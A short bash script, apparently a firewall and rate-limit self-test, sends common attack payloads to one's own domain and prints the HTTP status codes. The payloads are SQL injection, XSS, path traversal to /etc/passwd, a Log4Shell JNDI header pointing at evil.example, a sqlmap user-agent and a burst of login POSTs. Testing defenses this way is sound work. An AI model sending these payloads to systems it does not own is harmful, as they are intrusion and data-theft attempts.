#!/usr/bin/env bash
# Safe WAF / rate-limit test. ONLY run against YOUR OWN domain.
#   bash tools/attacks.sh https://traffic.<your-domain>
# Expected BEFORE Cloudflare rules: mostly 200.  AFTER: 403 (WAF) and 429 (rate limit).
set -u
H=${1:?usage: attacks.sh https://traffic.<your-domain>}
code() { curl -s -o /dev/null -m 10 -w '%{http_code}' "$@"; }
row() { printf "%-34s %s\n" "$1" "$2"; }

echo "Target: $H        $(date)"
echo "----------------------------------------------"
row "Normal request /api/health"        "$(code "$H/api/health")"
row "SQL injection (UNION SELECT)"      "$(code "$H/api/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users")"
row "SQL injection (' or 1=1)"          "$(code "$H/api/search?q=%27%20or%201%3D1--")"
row "XSS <script>"                      "$(code "$H/api/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E")"
row "Path traversal ../../etc/passwd"   "$(code "$H/api/search?q=..%2F..%2Fetc%2Fpasswd")"
row "Log4Shell header"                  "$(code -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$H/api/health")"
row "Scanner user-agent (sqlmap)"       "$(code -A 'sqlmap/1.7' "$H/api/health")"
row "AI crawler user-agent (GPTBot)"    "$(code -A 'GPTBot/1.0' "$H/")"
row "Admin path from outside Egypt*"    "$(code "$H/admin")"
echo "----------------------------------------------"
printf "%-34s " "15 rapid POST /api/login"
for i in $(seq 1 15); do printf '%s ' "$(code -X POST "$H/api/login")"; done; echo
echo "(* depends on the country rule you configured)"
